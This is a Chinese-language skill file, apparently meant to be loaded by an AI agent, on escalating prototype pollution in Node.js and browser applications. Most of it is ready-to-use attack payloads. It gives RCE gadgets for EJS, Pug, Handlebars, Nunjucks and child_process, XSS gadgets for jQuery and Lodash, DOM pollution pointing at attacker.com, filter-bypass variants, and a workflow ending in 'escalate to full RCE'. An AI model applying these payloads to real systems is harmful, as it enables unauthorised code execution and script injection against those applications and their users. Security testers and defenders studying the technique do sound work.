---
name: prototype-pollution-advanced
description: >-
  高级原型污染手册 —— 服务端 RCE、客户端 gadget、过滤器绕过以及检测技术。基础内容参见配套的
  ../prototype-pollution/。适用于已确认存在污染、需要升级为代码执行或寻找特定框架 gadget 的场景。
---

# SKILL: 高级原型污染 —— RCE 与 Gadget 利用

> **AI LOAD INSTRUCTION**：高级原型污染升级利用。涵盖通过模板引擎（EJS、Pug、Handlebars）实现的服务端 RCE、Node.js child_process gadget、客户端 script gadget、过滤器绕过模式以及系统化检测。请先加载 [../prototype-pollution/SKILL.md](../prototype-pollution/SKILL.md) 了解基础内容（merge sink、`__proto__` 与 `constructor.prototype`、基础探测）。

## 0. 相关路由

- [prototype-pollution](../prototype-pollution/SKILL.md) —— **首先加载**，了解 PP 基础、merge-sink 检测、基础探测
- [ssti-server-side-template-injection](../ssti-server-side-template-injection/SKILL.md) —— 模板引擎 RCE 背景（PP 通常通过模板 gadget 触发）
- [xss-cross-site-scripting](../xss-cross-site-scripting/SKILL.md) —— 客户端 PP gadget 最终达成 XSS

### 高级参考

加载 [KNOWN_GADGETS.md](./KNOWN_GADGETS.md) 获取按框架/库整理的全面 gadget 表，包含被污染属性、触发条件、影响以及受影响版本。

---

## 1. 服务端 PP → RCE

### 1.1 Node.js child_process.spawn —— Shell/ENV 注入

当 `child_process.spawn` 或 `child_process.fork` 在未显式指定 `env`/`shell` 选项的情况下被调用时，它会从 `Object.prototype` 继承：

```javascript
// Vulnerable pattern (very common):
const { execSync } = require('child_process');
execSync('ls');  // inherits shell, env from prototype

// Pollution for RCE:
Object.prototype.shell = '/proc/self/exe';
Object.prototype.argv0 = 'console.log(require("child_process").execSync("id").toString())//';
Object.prototype.NODE_OPTIONS = '--require /proc/self/cmdline';
// Next child_process call executes attacker code
```

另一种 ENV 污染方式：

```json
{"__proto__": {"shell": "node", "NODE_OPTIONS": "--require /proc/self/cmdline"}}
```

### 1.2 EJS（Embedded JavaScript Templates）

EJS 的 `render()` 会从对象属性读取 `opts`。污染 `outputFunctionName` 可将代码注入编译后的模板函数：

```json
// Pollution payload:
{"__proto__": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');s"}}

// When EJS renders ANY template after pollution:
// Compiled function includes: var x;process.mainModule.require('child_process').execSync('id');s = "";
// → RCE
```

检测：污染之后任何 EJS `res.render()` 调用都会触发它。

### 1.3 Pug（原名 Jade）

Pug 的编译器会从对象属性读取 `block`：

```json
{"__proto__": {"block": {"type": "Text", "val": "x]);process.mainModule.require('child_process').execSync('id');//"}}}
```

通过 `self` 选项的替代方式：

```json
{"__proto__": {"self": true, "line": "x]});process.mainModule.require('child_process').execSync('id');//"}}
```

### 1.4 Handlebars

Handlebars 模板编译会检查模板 AST 节点上的 `type` 和 `program`：

```json
{"__proto__": {"type": "Program", "body": [{"type": "MustacheStatement", "path": {"type": "PathExpression", "original": "constructor.constructor('return process.mainModule.require(`child_process`).execSync(`id`)')()","parts": ["constructor","constructor"]}, "params": [], "hash": null}]}}
```

通过 `allowProtoMethodsByDefault` 的简化方式：

```json
{"__proto__": {"allowProtoMethodsByDefault": true, "allowProtoPropertiesByDefault": true}}
// Then use {{#with this as |obj|}}{{obj.constructor.constructor "return process.mainModule.require('child_process').execSync('id')"}}{{/with}}
```

### 1.5 Nunjucks

```json
{"__proto__": {"type": "Code", "value": "global.process.mainModule.require('child_process').execSync('id')"}}
```

### 1.6 Express res.render（通用）

当 Express 调用 `res.render()` 时，选项会与 `app.locals` 和 `res.locals` 合并。被污染的原型属性会作为模板变量出现：

```json
{"__proto__": {"view options": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');s"}}}
```

---

## 2. 客户端原型污染

### 2.1 jQuery Gadget

`$.extend(true, {}, userInput)` 执行深度合并 —— 经典的 PP sink。

污染发生后，jQuery 的 HTML 方法会使用被污染的属性：

```javascript
// Pollution:
Object.prototype.innerHTML = '<img src=x onerror=alert(1)>';

// Trigger: any jQuery DOM manipulation that reads innerHTML from prototype
$('<div>').appendTo('body');  // may use polluted property
```

### 2.2 Lodash Gadget

```javascript
// Vulnerable functions (deep merge):
_.merge({}, userInput)
_.defaultsDeep({}, userInput)
_.set(obj, path, value)  // if path is attacker-controlled

// template() gadget:
Object.prototype.sourceURL = '\u000ajavascript:alert(1)//';
_.template('hello')();  // sourceURL injected into Function constructor
```

### 2.3 框架中的 Script Gadget

“Script gadget”是指框架中从 `Object.prototype` 读取并执行危险操作的代码路径：

| 框架 | Gadget 模式 | 被污染属性 | 影响 |
|---|---|---|---|
| jQuery | `$.html()`、元素创建 | `innerHTML`、`src` | XSS |
| Angular.js | `$interpolate` | `__defineGetter__` | XSS |
| Vue.js | 模板编译 | `template`、`render` | XSS |
| Ember.js | 组件渲染 | 各种视图属性 | XSS |
| Backbone.js | `_.template` | `sourceURL` | XSS |

### 2.4 DOM 属性污染

```javascript
Object.prototype.src = 'https://attacker.com/evil.js';
Object.prototype.href = 'javascript:alert(1)';
Object.prototype.action = 'https://attacker.com/phish';
// Any dynamically created element may inherit these
```

---

## 3. 检测技术

### 3.1 服务端黑盒检测

```
Step 1: Inject and check
  POST /api/endpoint
  {"__proto__":{"polluted":"yes"}}
  
  Then: GET /api/anything
  Check if response contains "polluted" or behavior changes

Step 2: Error-based detection
  {"__proto__":{"toString":1}}
  → If server crashes or returns 500, toString was overwritten
  
  {"__proto__":{"valueOf":1}}
  → Same crash-based detection

Step 3: Response differential
  {"__proto__":{"status":555}}
  → Check if HTTP status code changes to 555
  
  {"__proto__":{"content-type":"text/plain"}}
  → Check if Content-Type header changes
```

### 3.2 客户端黑盒检测

```javascript
// In browser console after interacting with the app:
Object.prototype.testPollution
// If returns a value → something polluted the prototype

// Automated: override defineProperty to detect writes
Object.defineProperty(Object.prototype, '__proto__', {
    set: function(v) { console.trace('PP detected!', v); }
});
```

### 3.3 自动化工具

| 工具 | 类型 | 用途 |
|---|---|---|
| **PPScan** | Burp Extension | 扫描服务端 PP |
| **server-side-prototype-pollution** | Burp Extension (Gareth Heyes) | 使用多种技术的高级服务端 PP 检测 |
| **ppfuzz** | CLI | 通过 URL fragment/query 对客户端 PP 进行模糊测试 |
| **ppmap** | CLI | 将客户端 PP 映射到已知 gadget |

---

## 4. 绕过 `__proto__` 过滤

### 4.1 constructor.prototype 路径

```json
// Instead of:
{"__proto__": {"polluted": "yes"}}

// Use:
{"constructor": {"prototype": {"polluted": "yes"}}}
```

### 4.2 方括号表示法变体

```
?constructor[prototype][polluted]=yes
?__proto__[polluted]=yes
?__pro__proto__to__[polluted]=yes   (if filter strips __proto__ once)
```

### 4.3 JSON 键变体

```json
{"__proto__": {"a": 1}}
{"constructor": {"prototype": {"a": 1}}}
{"__proto__\u0000": {"a": 1}}
```

### 4.4 关键区别：浅拷贝 vs 深拷贝

`Object.assign` 不会污染原型（浅拷贝，安全）。只有递归/深度合并函数存在漏洞。务必确认合并深度。

---

## 5. 利用流程

```
1. Find merge sink (../prototype-pollution/SKILL.md Section 0)
   └── JSON body parsed and deep-merged into server object

2. Confirm pollution:
   └── {"__proto__":{"testxyz":"1"}} → check if testxyz appears globally

3. Identify technology stack:
   ├── Express + EJS → outputFunctionName gadget (Section 1.2)
   ├── Express + Pug → block gadget (Section 1.3)
   ├── Express + Handlebars → type/program gadget (Section 1.4)
   ├── Any Node.js with child_process → shell/NODE_OPTIONS (Section 1.1)
   ├── Client-side jQuery → DOM gadgets (Section 2.1)
   ├── Client-side Lodash → template/sourceURL (Section 2.2)
   └── Unknown → try KNOWN_GADGETS.md systematically

4. Craft RCE/XSS payload matching gadget

5. Verify with safe payload first (sleep / DNS callback)

6. Escalate to full RCE
```

---

## 6. 决策树

```
Confirmed prototype pollution?
│
├── Server-side or client-side?
│   │
│   ├── SERVER-SIDE
│   │   ├── Template engine in use?
│   │   │   ├── EJS → __proto__.outputFunctionName (Section 1.2)
│   │   │   ├── Pug → __proto__.block (Section 1.3)
│   │   │   ├── Handlebars → __proto__.type (Section 1.4)
│   │   │   ├── Nunjucks → __proto__.type (Section 1.5)
│   │   │   └── Unknown → try each gadget from KNOWN_GADGETS.md
│   │   │
│   │   ├── child_process used anywhere?
│   │   │   ├── YES → __proto__.shell + NODE_OPTIONS (Section 1.1)
│   │   │   └── MAYBE → inject and trigger error to reveal stack
│   │   │
│   │   └── No known gadget?
│   │       ├── Try status code pollution: __proto__.status = 555
│   │       ├── Try header pollution: __proto__.content-type
│   │       └── Check KNOWN_GADGETS.md for framework match
│   │
│   └── CLIENT-SIDE
│       ├── jQuery loaded?
│       │   ├── YES → $.extend deep merge + DOM gadgets (Section 2.1)
│       │   └── Check ppmap for automated gadget detection
│       │
│       ├── Lodash loaded?
│       │   ├── YES → _.template sourceURL gadget (Section 2.2)
│       │   └── _.merge as both sink AND gadget
│       │
│       └── Framework (Angular/Vue/Ember)?
│           └── Script gadget lookup (Section 2.3)
│
├── __proto__ keyword filtered?
│   ├── Try constructor.prototype (Section 4.1)
│   ├── Try bracket notation (Section 4.2)
│   └── Try JSON key variations (Section 4.3)
│
└── Not confirmed yet?
    └── Go back to ../prototype-pollution/SKILL.md for detection
```

---

## 7. 快速参考 —— 关键 Payload

```json
// EJS RCE
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');s"}}

// Pug RCE
{"__proto__":{"block":{"type":"Text","val":"x]);process.mainModule.require('child_process').execSync('id');//"}}}

// child_process RCE (Node.js)
{"__proto__":{"shell":"node","NODE_OPTIONS":"--require /proc/self/cmdline"}}

// Lodash template XSS
{"__proto__":{"sourceURL":"\u000ajavascript:alert(1)//"}}

// Filter bypass (constructor path)
{"constructor":{"prototype":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');s"}}}

// Safe detection probe
{"__proto__":{"pptest123":"polluted"}}
```
